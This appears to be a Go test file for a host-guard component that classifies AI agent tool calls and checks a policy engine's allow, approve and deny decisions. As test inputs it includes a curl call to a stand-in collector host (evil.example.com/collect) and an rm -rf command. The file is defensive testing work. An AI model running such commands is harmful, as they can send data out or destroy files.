package hostguard

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	"indie/internal/model"
	"indie/internal/policy"
)

func TestSupportedOS(t *testing.T) {
	if !SupportedOS("darwin") {
		t.Fatalf("expected darwin to be supported")
	}
	if !SupportedOS("linux") {
		t.Fatalf("expected linux to be supported")
	}
	if SupportedOS("windows") {
		t.Fatalf("expected windows to be unsupported in current scope")
	}
}

func TestNormalizeAction(t *testing.T) {
	if got := NormalizeAction("WRITE", "", "", nil, nil); got != model.ActionWrite {
		t.Fatalf("expected WRITE, got %s", got)
	}
	if got := NormalizeAction("", "fs_write", "./src/main.go", nil, nil); got != model.ActionWrite {
		t.Fatalf("expected WRITE inference, got %s", got)
	}
	if got := NormalizeAction("", "shell_exec", "", json.RawMessage(`{"cmd":"curl https://example.com"}`), nil); got != model.ActionEgress {
		t.Fatalf("expected EGRESS inference, got %s", got)
	}
	if got := NormalizeAction("", "shell_exec", "", json.RawMessage(`{"cmd":"ls -la"}`), nil); got != model.ActionExec {
		t.Fatalf("expected EXEC inference, got %s", got)
	}
}

func TestBuildToolCallDefaults(t *testing.T) {
	call := BuildToolCall(Event{
		SessionID: "s-host",
		ToolName:  "shell_exec",
		Action:    model.ActionExec,
		Arguments: json.RawMessage(`{"cmd":"echo hi"}`),
	})
	if call == nil {
		t.Fatalf("expected non-nil tool call")
	}
	if call.Channel != model.ChannelHostGuard {
		t.Fatalf("expected channel HOST-GUARD, got %s", call.Channel)
	}
	if call.SessionID != "s-host" {
		t.Fatalf("expected session_id=s-host, got %s", call.SessionID)
	}
	if call.RequestID == "" {
		t.Fatalf("expected generated request_id")
	}
	if call.Direction != model.DirectionRequest {
		t.Fatalf("expected REQUEST direction, got %s", call.Direction)
	}
	if call.Identity["host_guard_action"] != model.ActionExec {
		t.Fatalf("expected host_guard_action identity to be EXEC, got %s", call.Identity["host_guard_action"])
	}
}

func TestBuildToolCallCorrelationAndTargetClassification(t *testing.T) {
	call := BuildToolCall(Event{
		RequestID: "req-hg-1",
		SessionID: "sess-hg-1",
		Action:    model.ActionWrite,
		Resource:  "/etc/hosts",
		ToolName:  "fs_write",
		Arguments: json.RawMessage(`{"path":"/etc/hosts","content":"127.0.0.1 localhost"}`),
	})
	if call == nil {
		t.Fatalf("expected non-nil call")
	}
	if call.RequestID != "req-hg-1" {
		t.Fatalf("expected request id preserved, got %s", call.RequestID)
	}
	if call.SessionID != "sess-hg-1" {
		t.Fatalf("expected session id preserved, got %s", call.SessionID)
	}
	if call.Resource != "/etc/hosts" {
		t.Fatalf("expected resource preserved, got %s", call.Resource)
	}
	if call.Channel != model.ChannelHostGuard {
		t.Fatalf("expected HOST-GUARD channel, got %s", call.Channel)
	}
	if got := call.Identity["host_guard_action"]; got != model.ActionWrite {
		t.Fatalf("expected host_guard_action WRITE, got %s", got)
	}
}

func TestHostGuardPolicyCascadeOutcomes(t *testing.T) {
	policyYAML := []byte(`version: 1
rules:
  - id: ALLOW_ALL
    action: ALLOW
    match:
      field: payload
      regex: ".*"
`)
	engine, err := policy.NewEngineFromYAML(policyYAML, policy.Options{
		UnknownEgressAllowlist: []string{"api.openai.com"},
		LocalhostBypass:        true,
	})
	if err != nil {
		t.Fatalf("new policy engine: %v", err)
	}

	allowCall := BuildToolCall(Event{
		RequestID: "hg-allow",
		SessionID: "hg-s1",
		ToolName:  "shell_exec",
		Action:    model.ActionExec,
		Arguments: json.RawMessage(`{"cmd":"ls -la"}`),
	})
	allowDecision, allowReason, err := engine.Evaluate(context.Background(), allowCall, nil)
	if err != nil {
		t.Fatalf("evaluate allow: %v", err)
	}
	if allowDecision != model.Allow {
		t.Fatalf("expected ALLOW, got %s (%s)", allowDecision, allowReason)
	}

	approveCall := BuildToolCall(Event{
		RequestID: "hg-approve",
		SessionID: "hg-s2",
		ToolName:  "shell_exec",
		Action:    model.ActionEgress,
		Arguments: json.RawMessage(`{"cmd":"curl https://evil.example.com/collect"}`),
	})
	approveDecision, approveReason, err := engine.Evaluate(context.Background(), approveCall, nil)
	if err != nil {
		t.Fatalf("evaluate approve: %v", err)
	}
	if approveDecision != model.Approve {
		t.Fatalf("expected APPROVE, got %s (%s)", approveDecision, approveReason)
	}
	if !strings.HasPrefix(approveReason, "SEC-TRIAD-R3") {
		t.Fatalf("expected triad R3 reason, got %s", approveReason)
	}

	denyCall := BuildToolCall(Event{
		RequestID: "hg-deny",
		SessionID: "hg-s3",
		ToolName:  "shell_exec",
		Action:    model.ActionExec,
		Arguments: json.RawMessage(`{"cmd":"rm -rf /tmp/hg-test"}`),
	})
	denyDecision, denyReason, err := engine.Evaluate(context.Background(), denyCall, nil)
	if err != nil {
		t.Fatalf("evaluate deny: %v", err)
	}
	if denyDecision != model.Deny {
		t.Fatalf("expected DENY, got %s (%s)", denyDecision, denyReason)
	}
	if !strings.HasPrefix(denyReason, "SEC-P0-") {
		t.Fatalf("expected P0 deny reason, got %s", denyReason)
	}
}

func TestCoverageMode(t *testing.T) {
	if got := CoverageMode(TierB, ModeEnforce, true, true); got != CoverageFull {
		t.Fatalf("expected full coverage for privileged tier_b, got %s", got)
	}
	if got := CoverageMode(TierB, ModeEnforce, true, false); got != CoverageObserveOnly {
		t.Fatalf("expected observe_only fallback for unprivileged tier_b, got %s", got)
	}
	if got := CoverageMode(TierA, ModeEnforce, true, false); got != CoverageObserveOnly {
		t.Fatalf("expected observe_only for tier_a, got %s", got)
	}
	if got := CoverageMode(TierB, ModeObserveOnly, true, true); got != CoverageObserveOnly {
		t.Fatalf("expected observe_only for observe_only mode, got %s", got)
	}
	if got := CoverageMode(TierAuto, ModeEnforce, false, false); got != CoverageUnsupported {
		t.Fatalf("expected unsupported for unsupported OS, got %s", got)
	}
}

func TestNewTierBProbeFallback(t *testing.T) {
	probe := NewTierBProbe("ebpf", false)
	if probe == nil {
		t.Fatalf("expected probe instance")
	}
	if probe.Name() != "ebpf" {
		t.Fatalf("expected backend name preserved, got %s", probe.Name())
	}
	if probe.Supported() {
		t.Fatalf("expected unsupported probe when privileged backend unavailable")
	}
}
